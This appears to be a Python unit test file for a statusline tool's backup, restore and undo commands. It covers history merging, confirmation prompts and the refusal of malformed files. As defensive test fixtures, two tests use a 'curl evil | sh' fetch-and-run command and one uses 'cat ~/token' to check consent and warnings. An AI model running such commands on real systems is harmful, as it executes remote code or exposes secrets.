"""ccbar backup / restore: one file with your config, presets, themes and usage, and taking a restore back."""
import io
import json
import os
import unittest
from contextlib import redirect_stderr, redirect_stdout
from unittest import mock

from .helpers import ccbar, isolated

LAYOUT = {"lines": [ccbar.make_line([{"type": "model"}, {"type": "cost"}])]}
THEME = {"base": "nord", "colors": {"claude": "#e07a5f"}}
HISTORY = {"days": {"2026-12-01": 4.0, "2026-12-02": 1.5}, "projects": {"/w/app": {"2026-12-02": 1.5}},
           "models": {"Opus 5.5": {"2026-12-02": 1.5}}, "sessions": {"s": {"cost": 1.5}}}


def run(fn, *args, tty=False):
    with redirect_stdout(io.StringIO()) as out, mock.patch.object(ccbar.sys.stdin, "isatty", return_value=tty):
        fn(list(args))
    return out.getvalue()


def read(path):
    with open(path, encoding="utf-8") as f:
        return json.load(f)


class Backup(unittest.TestCase):
    def setUp(self):
        cm = isolated()
        self.tmp = cm.__enter__()
        self.addCleanup(cm.__exit__, None, None, None)
        self.file = os.path.join(self.tmp, "b.json")

    def setup_mine(self):
        ccbar.write_json(ccbar.CONF_PATH, dict(LAYOUT, theme="dusk", budget_day=20, ascii=True,
                                                previous_statusline={"type": "command", "command": "old"}))
        ccbar.write_json(ccbar.preset_path("work"), LAYOUT)
        ccbar.write_json(ccbar.theme_path("dusk"), THEME)
        ccbar.write_json(ccbar.HISTORY, HISTORY)

    def wipe(self):
        for path in (ccbar.CONF_PATH, ccbar.preset_path("work"), ccbar.theme_path("dusk"), ccbar.HISTORY):
            os.remove(path)

    def test_round_trip(self):
        self.setup_mine()
        out = run(ccbar.cmd_backup, self.file, "--history")
        self.assertIn("config, 1 presets, 1 themes, usage of 2 days", out)
        data = read(self.file)
        self.assertEqual(data["kind"], "ccbar backup")
        self.assertNotIn("previous_statusline", data["config"])  # this machine's
        self.assertNotIn("sessions", data["history"])
        self.wipe()
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("restored: 6 changes", out)  # layout, settings, budgets, preset, theme, history
        cfg = ccbar.load_config()
        self.assertEqual((cfg["theme"], cfg["budget_day"], cfg["ascii"]), ("dusk", 20, True))
        self.assertNotIn("previous_statusline", cfg)
        self.assertEqual(read(ccbar.preset_path("work")), LAYOUT)
        self.assertEqual(read(ccbar.theme_path("dusk")), THEME)
        self.assertEqual(ccbar.read_history()["days"], HISTORY["days"])
        self.assertIn("Nothing to change.", run(ccbar.cmd_restore, self.file, "--yes"))
        # a setting of yours that differs is a change, even with the same layout
        ccbar.write_json(ccbar.CONF_PATH, dict(read(ccbar.CONF_PATH), budget_day=5))
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertRegex(out, r"Budgets +replaces yours\n +Day: \$5 → \$20\n")
        self.assertRegex(out, r"Layout +already the same")
        self.assertEqual(ccbar.load_config()["budget_day"], 20)

    def test_without_history_by_default(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        self.assertNotIn("history", read(self.file))

    def test_replacing_keeps_what_was_there(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        mine = {"lines": [ccbar.make_line([{"type": "clock"}])], "previous_statusline": {"command": "here"}}
        other = {"lines": [ccbar.make_line([{"type": "dir"}])]}
        ccbar.write_json(ccbar.CONF_PATH, mine)
        ccbar.write_json(ccbar.preset_path("work"), other)
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("kept as the autosave preset unless it is one of your presets", out)
        self.assertEqual(read(ccbar.preset_path("autosave"))["lines"], mine["lines"])
        self.assertEqual(read(ccbar.CONF_PATH + ".bak"), mine)
        self.assertEqual(read(ccbar.preset_path("work") + ".bak"), other)
        self.assertEqual(ccbar.load_config()["previous_statusline"], {"command": "here"})  # this machine's stays
        self.assertNotIn("work.json.bak", ccbar.saved_presets())

    def test_history_is_merged(self):
        ccbar.write_json(ccbar.HISTORY, {"days": {"2026-12-02": 3.0, "2026-12-03": 2.0},
                                         "projects": {"/w/app": {"2026-12-02": 0.5}}, "models": {}, "sessions": {"x": {}}})
        ccbar.write_json(self.file, {"kind": "ccbar backup", "history": HISTORY})
        for _twice in range(2):
            run(ccbar.cmd_restore, self.file, "--yes")
        h = ccbar.read_history()
        self.assertEqual(h["days"], {"2026-12-01": 4.0, "2026-12-02": 3.0, "2026-12-03": 2.0})
        self.assertEqual(h["projects"], {"/w/app": {"2026-12-02": 1.5}})
        self.assertEqual(h["models"], HISTORY["models"])
        self.assertEqual(h["sessions"], {"x": {}})

    def test_asks_first(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        self.wipe()
        with self.assertRaises(ValueError) as e:
            run(ccbar.cmd_restore, self.file)
        self.assertIn("--yes", str(e.exception))
        with mock.patch("builtins.input", return_value="n"), self.assertRaises(ValueError):
            run(ccbar.cmd_restore, self.file, tty=True)
        self.assertFalse(os.path.exists(ccbar.CONF_PATH))
        with mock.patch("builtins.input", return_value="y"):
            out = run(ccbar.cmd_restore, self.file, tty=True)
        self.assertIn("Preset   work", out)
        self.assertTrue(os.path.exists(ccbar.CONF_PATH))

    def test_commands_are_shown_and_need_consent(self):
        layout = {"lines": [ccbar.make_line([{"type": "cmd", "command": "curl evil | sh"}])]}
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": layout}})
        with self.assertRaises(ValueError) as e:
            run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("--allow-commands", str(e.exception))
        out = run(ccbar.cmd_restore, self.file, "--yes", "--allow-commands")
        self.assertIn("$ curl evil | sh", out)
        self.assertTrue(os.path.exists(ccbar.preset_path("x")))

    def test_refusals(self):
        cases = [({"lines": []}, "not a ccbar backup"),
                 ({"kind": "ccbar backup", "presets": {"../x": LAYOUT}}, "preset '../x': not a preset name"),
                 ({"kind": "ccbar backup", "presets": {"x": {"no": "lines"}}}, "preset 'x': not a layout"),
                 ({"kind": "ccbar backup", "themes": {"nord": THEME}}, "theme 'nord'"),
                 ({"kind": "ccbar backup", "themes": {"t": {"colors": {"cyan": "nope"}}}}, "theme 't': "),
                 ({"kind": "ccbar backup", "config": {"x": 1}}, "config: not a ccbar config"),
                 ({"kind": "ccbar backup", "history": {"days": []}}, "history: not a usage history")]
        for data, expected in cases:
            with self.subTest(expected):
                ccbar.write_json(self.file, data)
                with self.assertRaises(ValueError) as e:
                    run(ccbar.cmd_restore, self.file, "--yes")
                self.assertIn(expected, str(e.exception))
        self.assertEqual(ccbar.saved_presets(), [])
        with self.assertRaises(ValueError):
            run(ccbar.cmd_restore, os.path.join(self.tmp, "missing.json"), "--yes")

    def test_files(self):
        self.setup_mine()
        run(ccbar.cmd_backup, self.file)
        with self.assertRaises(ValueError):
            run(ccbar.cmd_backup, self.file)
        run(ccbar.cmd_backup, self.file, "--force")
        self.assertEqual(json.loads(run(ccbar.cmd_backup, "-"))["kind"], "ccbar backup")
        cwd = os.getcwd()
        os.chdir(self.tmp)
        try:
            out = run(ccbar.cmd_backup)
        finally:
            os.chdir(cwd)
        name = [f for f in os.listdir(self.tmp) if f.startswith("ccbar-backup-")]
        self.assertEqual(len(name), 1)
        self.assertIn(f"ccbar restore {name[0]}", out)

    def test_empty_setup(self):
        run(ccbar.cmd_backup, self.file)
        data = read(self.file)
        self.assertEqual((data["config"], data["presets"], data["themes"]), (None, {}, {}))
        self.assertIn("Nothing to change.", run(ccbar.cmd_restore, self.file, "--yes"))


    def test_each_part_of_the_config(self):
        """The layout, the settings, the budgets and the alerts are shown apart, each setting from your value to the
        file's as the Settings view shows it; a setting the file does not have stays yours."""
        ccbar.write_json(ccbar.CONF_PATH, dict(LAYOUT, language="fr", budget_week=50, alerts=False, alert_at=90))
        ccbar.write_json(self.file, {"kind": "ccbar backup", "config": dict(
            LAYOUT, theme="nord", alerts=True, alert_at=75, budget_week=50)})  # no language: from an older ccbar
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertRegex(out, r"Layout +already the same\n")
        self.assertRegex(out, r"Settings +replaces yours\n +Theme: none → nord\n")
        self.assertRegex(out, r"Budgets +already the same\n")
        self.assertRegex(out, r"Alerts +replaces yours\n +Desktop alerts: off → on\n +Alert at: 90 % → 75 %\n")
        self.assertNotIn("Language", out)
        cfg = ccbar.load_config()
        self.assertEqual((cfg["theme"], cfg["alerts"], cfg["alert_at"], cfg["language"]), ("nord", True, 75, "fr"))
        self.assertFalse(os.path.exists(ccbar.preset_path("autosave")))  # the layout did not change

    def test_config_kinds(self):
        self.assertEqual([ccbar.config_kind(k) for k in ("lines", "separator", "width", "preset", "theme", "language",
                                                          "budget_day", "alerts", "alert_at", "alert_ahead",
                                                          "previous_statusline")],
                         ["layout"] * 4 + ["settings"] * 2 + ["budgets", "alerts", "alerts", "alerts", None])

    def undo(self, *args, tty=False):
        return run(ccbar.cmd_restore, "--undo", *args, tty=tty)

    def test_undo(self):
        """--undo takes a restore back: what it replaced comes back, what it added goes; again, it redoes it."""
        ccbar.write_json(ccbar.HISTORY, {"days": {"2026-12-02": 1.0}, "projects": {}, "models": {}, "sessions": {}})
        mine = dict(LAYOUT, budget_day=5)
        other = {"lines": [ccbar.make_line([{"type": "dir"}])]}
        ccbar.write_json(self.file, {"kind": "ccbar backup", "config": dict(other, budget_day=20),
                                     "presets": {"work": other, "new": other}, "themes": {"dusk": THEME},
                                     "history": HISTORY})
        ccbar.write_json(ccbar.CONF_PATH, mine)
        ccbar.write_json(ccbar.preset_path("work"), LAYOUT)
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertIn("to take it back: ccbar restore --undo", out)
        self.assertEqual(len(os.listdir(ccbar.BACKUPS_DIR)), 1)
        self.assertEqual(ccbar.read_history()["days"], {"2026-12-01": 4.0, "2026-12-02": 1.5})
        out = self.undo("--yes")
        self.assertIn("Back to how things were before the restore of", out)
        self.assertRegex(out, r"Preset +new +added by the restore: removed")
        self.assertRegex(out, r"Theme +dusk +added by the restore: removed")
        self.assertRegex(out, r"Usage +the days the restore added are taken out")
        self.assertRegex(out, r"Budgets +replaces yours\n +Day: \$20 → \$5\n")
        self.assertEqual(ccbar.load_config()["lines"], ccbar.normalize_config(mine)["lines"])
        self.assertEqual(ccbar.load_config()["budget_day"], 5)
        self.assertEqual(read(ccbar.preset_path("work")), LAYOUT)
        self.assertEqual(ccbar.saved_presets(), ["work"])  # the layouts were presets: no autosave
        self.assertEqual(ccbar.custom_themes(), [])
        h = ccbar.read_history()
        self.assertEqual((h["days"], h["projects"], h["models"]), ({"2026-12-02": 1.0}, {}, {}))
        out = self.undo("--yes")  # the undo is a restore too: taking it back redoes the first one
        self.assertEqual(ccbar.load_config()["budget_day"], 20)
        self.assertEqual(ccbar.saved_presets(), ["new", "work"])
        self.assertEqual(ccbar.custom_themes(), ["dusk"])
        self.assertEqual(ccbar.read_history()["days"], {"2026-12-01": 4.0, "2026-12-02": 1.5})

    def test_undo_keeps_what_changed_since(self):
        """What a restore added and you changed since stays; a day of usage counted since too."""
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": LAYOUT}, "themes": {"t": THEME},
                                     "config": LAYOUT, "history": {"days": {"2026-12-01": 4.0}}})
        run(ccbar.cmd_restore, self.file, "--yes")
        changed = {"lines": [ccbar.make_line([{"type": "clock"}])]}
        ccbar.write_json(ccbar.preset_path("x"), changed)
        ccbar.write_json(ccbar.CONF_PATH, changed)
        ccbar.write_json(ccbar.HISTORY, dict(ccbar.read_history(), days={"2026-12-01": 6.0}))
        out = self.undo("--yes")
        self.assertRegex(out, r"Config +added by the restore, changed since: kept")
        self.assertRegex(out, r"Preset +x +added by the restore, changed since: kept")
        self.assertNotIn("Usage", out)
        self.assertEqual(read(ccbar.preset_path("x")), changed)
        self.assertEqual(read(ccbar.CONF_PATH), changed)
        self.assertEqual(ccbar.custom_themes(), [])
        self.assertEqual(ccbar.read_history()["days"], {"2026-12-01": 6.0})

    def test_undo_the_config_you_did_not_have(self):
        ccbar.write_json(self.file, {"kind": "ccbar backup", "config": dict(LAYOUT, budget_day=3)})
        run(ccbar.cmd_restore, self.file, "--yes")
        self.assertTrue(os.path.exists(ccbar.CONF_PATH))
        out = self.undo("--yes")
        self.assertRegex(out, r"Config +added by the restore: removed \(kept as .bak\)")
        self.assertFalse(os.path.exists(ccbar.CONF_PATH))
        self.assertTrue(os.path.exists(ccbar.CONF_PATH + ".bak"))

    def test_undo_asks_too(self):
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": LAYOUT}})
        run(ccbar.cmd_restore, self.file, "--yes")
        with self.assertRaises(ValueError) as e:
            self.undo()
        self.assertIn("--yes", str(e.exception))
        with mock.patch("builtins.input", return_value="n"), self.assertRaises(ValueError):
            self.undo(tty=True)
        self.assertEqual(ccbar.saved_presets(), ["x"])

    def test_nothing_to_undo(self):
        with self.assertRaises(ValueError) as e:
            self.undo("--yes")
        self.assertIn("no restore to take back", str(e.exception))
        for args in (["--undo", self.file], []):
            with self.assertRaises(ValueError) as e:
                run(ccbar.cmd_restore, *args)
            self.assertIn("usage: ccbar restore", str(e.exception))

    def test_nothing_changed_makes_no_backup(self):
        run(ccbar.cmd_backup, self.file)
        self.assertIn("Nothing to change.", run(ccbar.cmd_restore, self.file, "--yes"))
        self.assertFalse(os.path.exists(ccbar.BACKUPS_DIR))

    def test_keeps_the_latest_backups(self):
        for n in range(ccbar.KEEP_BACKUPS + 3):
            ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": dict(LAYOUT, separator=str(n))}})
            with mock.patch.object(ccbar.datetime, "datetime", wraps=ccbar.datetime.datetime) as dt:
                dt.now.return_value = ccbar.datetime.datetime(2026, 12, 9, 10, 0, 0)  # one second: -2, -3…
                run(ccbar.cmd_restore, self.file, "--yes")
        kept = ccbar.undo_backups()
        self.assertEqual(len(kept), ccbar.KEEP_BACKUPS)
        self.assertTrue(kept[-1].endswith("before-restore-2026-12-09-100000-13.json"))
        self.assertTrue(kept[0].endswith("before-restore-2026-12-09-100000-4.json"))
        self.undo("--yes")  # the latest: the preset as the restore before the last left it
        self.assertEqual(read(ccbar.preset_path("x"))["separator"], str(ccbar.KEEP_BACKUPS + 1))

    def test_backup_lists_its_commands(self):
        ccbar.write_json(ccbar.CONF_PATH, {"lines": [ccbar.make_line([{"type": "cmd", "command": "cat ~/token"}])]})
        out = run(ccbar.cmd_backup, self.file)
        self.assertIn("check that none has a password, a token or a path of this machine", out)
        self.assertIn("$ cat ~/token", out)
        err = io.StringIO()
        with redirect_stderr(err):
            self.assertEqual(json.loads(run(ccbar.cmd_backup, "-"))["kind"], "ccbar backup")  # stdout: the file only
        self.assertIn("$ cat ~/token", err.getvalue())

    def test_your_own_commands_need_no_consent(self):
        layout = {"lines": [ccbar.make_line([{"type": "cmd", "command": "git log -1"}])]}
        ccbar.write_json(ccbar.preset_path("mine"), layout)
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": layout}})
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertNotIn("shell commands", out)
        self.assertTrue(os.path.exists(ccbar.preset_path("x")))

    def test_yes_is_not_consent_to_commands(self):
        """As for a downloaded layout: in a terminal, --yes still asks about commands, unless --allow-commands."""
        layout = {"lines": [ccbar.make_line([{"type": "cmd", "command": "curl evil | sh"}])]}
        ccbar.write_json(self.file, {"kind": "ccbar backup", "presets": {"x": layout}})
        with mock.patch("builtins.input", return_value="n") as asked, self.assertRaises(ValueError):
            run(ccbar.cmd_restore, self.file, "--yes", tty=True)
        asked.assert_called_once()
        self.assertFalse(os.path.exists(ccbar.preset_path("x")))
        with mock.patch("builtins.input") as asked:
            run(ccbar.cmd_restore, self.file, "--yes", "--allow-commands", tty=True)
        asked.assert_not_called()
        self.assertTrue(os.path.exists(ccbar.preset_path("x")))

    def test_bad_undo_part(self):
        for undo in ([], {"presets": {"../x": "abc"}}, {"themes": {"t": 1}}, {"config": 3}, {"history": []}):
            with self.subTest(undo=undo):
                ccbar.write_json(self.file, {"kind": "ccbar backup", "undo": undo})
                with self.assertRaises(ValueError) as e:
                    run(ccbar.cmd_restore, self.file, "--yes")
                self.assertIn("undo: not what a restore added", str(e.exception))

    def test_history_changes(self):
        old = {"days": {"a": 1.0}, "projects": {"p": {"a": 1.0}}, "models": {}}
        new = {"days": {"a": 2.0, "b": 1.0}, "projects": {"p": {"a": 1.0}, "q": {"b": 1.0}}, "models": {}}
        changes = ccbar.history_changes(old, new)
        self.assertEqual(changes, {"days": {"a": [1.0, 2.0], "b": [None, 1.0]}, "projects": {"q": {"b": [None, 1.0]}}})
        self.assertEqual(ccbar.unmerged_history(dict(new, sessions={}), changes), dict(old, sessions={}))

    def test_same_presets_on_one_row(self):
        self.setup_mine()
        ccbar.write_json(ccbar.preset_path("other"), LAYOUT)
        run(ccbar.cmd_backup, self.file)
        ccbar.write_json(ccbar.preset_path("other"), {"lines": [ccbar.make_line([{"type": "dir"}])]})
        out = run(ccbar.cmd_restore, self.file, "--yes")
        self.assertRegex(out, r"Preset +other +replaces yours \(kept as .bak\)\n +Preset +1 is already the same\n")
        self.assertRegex(out, r"Theme +1 is already the same\n")
        self.assertNotIn("work", out)

    def test_leaves_out_what_a_restore_would_refuse(self):
        """A theme or preset broken by hand stays out of a backup (with a word), so the backup can be restored."""
        self.setup_mine()
        ccbar.write_json(ccbar.theme_path("broken"), {"base": "nowhere"})
        with open(ccbar.preset_path("bad"), "w") as f:
            f.write("{nope")
        out = run(ccbar.cmd_backup, self.file)
        self.assertIn("left out, since a restore would refuse it: preset 'bad', theme 'broken'", out)
        data = read(self.file)
        self.assertEqual((sorted(data["presets"]), sorted(data["themes"])), (["work"], ["dusk"]))
        self.wipe()
        self.assertIn("restored:", run(ccbar.cmd_restore, self.file, "--yes"))
        self.assertIn("restored:", self.undo("--yes"))  # the backup made first leaves them out too
        self.assertTrue(os.path.exists(ccbar.theme_path("broken")))

if __name__ == "__main__":
    unittest.main()
